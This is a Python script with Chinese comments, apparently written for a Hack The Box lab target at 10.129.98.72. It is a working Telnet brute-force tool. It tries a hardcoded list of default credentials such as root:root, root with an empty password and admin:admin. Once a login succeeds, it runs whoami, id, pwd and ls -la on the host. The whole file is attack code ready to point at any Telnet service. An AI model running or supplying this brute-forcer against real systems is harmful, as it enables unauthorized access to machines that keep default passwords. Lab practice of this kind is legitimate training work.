#!/usr/bin/env python
# -*- coding: utf-8 -*-
"""
简单Telnet攻击 - 测试连接和暴力破解
"""

import socket
import time

def test_connection(host, port):
    """测试连接"""
    print(f"[*] 测试连接到 {host}:{port}...")
    
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(5)
        sock.connect((host, port))
        
        print(f"[+] ✅ 连接成功!")
        
        # 读取欢迎信息
        time.sleep(1)
        data = sock.recv(4096)
        print(f"\n服务器响应:")
        print("=" * 80)
        print(data.decode('utf-8', errors='ignore'))
        print("=" * 80)
        
        sock.close()
        return True
        
    except Exception as e:
        print(f"[-] ❌ 连接失败: {e}")
        return False

def try_login_simple(host, port, username, password):
    """简单登录尝试"""
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10)
        sock.connect((host, port))
        
        # 等待欢迎信息
        time.sleep(0.5)
        welcome = sock.recv(4096)
        
        # 发送用户名
        sock.send((username + "\n").encode('utf-8'))
        time.sleep(0.5)
        
        # 读取密码提示
        prompt = sock.recv(4096)
        
        # 发送密码
        sock.send((password + "\n").encode('utf-8'))
        time.sleep(2)
        
        # 读取响应
        response = sock.recv(4096).decode('utf-8', errors='ignore')
        
        # 检查登录结果
        if "incorrect" in response.lower() or "failed" in response.lower():
            sock.close()
            return False, None
        
        # 尝试执行命令验证
        sock.send(b"id\n")
        time.sleep(1)
        verify = sock.recv(4096).decode('utf-8', errors='ignore')
        
        if "uid=" in verify:
            return True, sock
        
        sock.close()
        return False, None
        
    except Exception as e:
        print(f"    错误: {e}")
        return False, None

def brute_force(host, port):
    """暴力破解"""
    print(f"\n[*] 开始暴力破解...")
    print()
    
    # 常见凭据
    credentials = [
        ("root", "root"),
        ("root", "toor"),
        ("root", "password"),
        ("root", ""),
        ("admin", "admin"),
        ("admin", "password"),
        ("user", "user"),
        ("guest", "guest"),
    ]
    
    for i, (user, pwd) in enumerate(credentials, 1):
        pwd_display = pwd if pwd else "(空)"
        print(f"[{i}/{len(credentials)}] {user}:{pwd_display} ", end="", flush=True)
        
        success, sock = try_login_simple(host, port, user, pwd)
        
        if success:
            print("✅ 成功!")
            print()
            print("=" * 80)
            print("🎉 登录成功!")
            print("=" * 80)
            print(f"凭据: {user}:{pwd_display}")
            print()
            
            # 执行一些命令
            print("[*] 执行命令...")
            print()
            
            commands = ["whoami", "id", "pwd", "ls -la"]
            
            for cmd in commands:
                print(f"$ {cmd}")
                sock.send((cmd + "\n").encode('utf-8'))
                time.sleep(1)
                output = sock.recv(8192).decode('utf-8', errors='ignore')
                print(output)
                print()
            
            sock.close()
            return True
        else:
            print("❌")
    
    print()
    print("[-] 所有凭据都失败了")
    return False

def main():
    host = "10.129.98.72"
    port = 23
    
    print()
    print("=" * 80)
    print("🎯 HTB Telnet攻击")
    print("=" * 80)
    print()
    
    # 测试连接
    if not test_connection(host, port):
        print("[-] 无法连接到目标")
        return
    
    print()
    
    # 暴力破解
    brute_force(host, port)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n\n[*] 用户中断")
    except Exception as e:
        print(f"\n[-] 错误: {e}")
        import traceback
        traceback.print_exc()
